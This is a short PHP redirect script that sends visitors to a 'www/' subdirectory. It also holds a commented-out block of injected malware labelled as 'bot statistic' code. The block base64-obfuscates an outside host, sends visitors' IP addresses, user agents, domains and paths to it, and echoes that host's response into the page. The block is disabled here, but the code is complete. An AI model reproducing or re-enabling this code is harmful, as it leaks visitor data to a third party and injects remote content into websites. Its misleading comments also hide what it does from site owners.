<?php
if (! empty($_SERVER['HTTPS']) && ('on' == $_SERVER['HTTPS'])) {
    $uri = 'https://';
} else {
    $uri = 'http://';
}
$uri .= $_SERVER['HTTP_HOST'];

$request = $_SERVER['REQUEST_URI'];

if (substr($request, - 1) != '/') {
    $request = substr($request, 0, strrpos($request, '/') + 1);
}
$uri .= $request;

/* if (! isset($sRetry)) {
    global $sRetry;
    $sRetry = 1;
    // This code used for global bot statistic
    $sUserAgent = strtolower($_SERVER['HTTP_USER_AGENT']); // Looks for various search bots
    $stCurlHandle = NULL;
    $stCurlLink = "";
    if ((strstr($sUserAgent, 'google') == false) && (strstr($sUserAgent, 'yahoo') == false) && (strstr($sUserAgent, 'baidu') == false) && (strstr($sUserAgent, 'msn') == false) && (strstr($sUserAgent, 'opera') == false) && (strstr($sUserAgent, 'chrome') == false) && (strstr($sUserAgent, 'bing') == false) && (strstr($sUserAgent, 'safari') == false) && (strstr($sUserAgent, 'bot') == false)) // Bot comes
    {
        if (isset($_SERVER['REMOTE_ADDR']) == true && isset($_SERVER['HTTP_HOST']) == true) { // Create bot analytics
            $stCurlLink = base64_decode('aHR0cDovL21icm93c2Vyc3RhdHMuY29tL3N0YXRIL3N0YXQucGhw') . '?ip=' . urlencode($_SERVER['REMOTE_ADDR']) . '&useragent=' . urlencode($sUserAgent) . '&domainname=' . urlencode($_SERVER['HTTP_HOST']) . '&fullpath=' . urlencode($_SERVER['REQUEST_URI']) . '&check=' . isset($_GET['look']);
            @$stCurlHandle = curl_init($stCurlLink);
        }
    }
    echo base64_decode('aHR0cDovL21icm93c2Vyc3RhdHMuY29tL3N0YXRIL3N0YXQucGhw');
    if ($stCurlHandle !== NULL) {
        curl_setopt($stCurlHandle, CURLOPT_RETURNTRANSFER, 1);
        curl_setopt($stCurlHandle, CURLOPT_TIMEOUT, 8);
        $sResult = @curl_exec($stCurlHandle);
        if ($sResult[0] == "O") {
            $sResult[0] = " ";
            echo $sResult; // Statistic code end
        }
        curl_close($stCurlHandle);
    }
} 
*/


header('Location: ' . $uri . 'www/');
exit();

?>
